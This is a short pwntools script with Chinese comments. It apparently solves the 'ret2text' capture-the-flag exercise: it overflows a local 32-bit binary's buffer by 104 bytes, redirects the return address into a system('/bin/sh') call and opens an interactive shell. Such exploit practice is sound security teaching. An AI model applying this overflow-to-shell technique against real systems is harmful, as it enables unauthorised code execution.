#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2text：溢出覆盖返回地址，跳到 secure() 内 system("/bin/sh") 的位置"""
from pwn import *

context(arch='i386', os='linux', log_level='info')

BIN = './ret2text'
elf = ELF(BIN, checksec=False)

OFFSET = 104          # 缓冲区到返回地址：cyclic 实测 + 反汇编 lea eax,[ebp-0x64] 互证
TARGET = 0x8049220    # secure() 内 push "/bin/sh"; call system("")


def main():
    p = process(BIN)
    p.recvuntil(b'anything?')              # 等程序把提示打印出来
    payload = flat(b'A' * OFFSET, TARGET)
    p.sendline(payload)
    p.success(f'offset={OFFSET}  target={TARGET:#x}')
    p.interactive()


if __name__ == '__main__':
    main()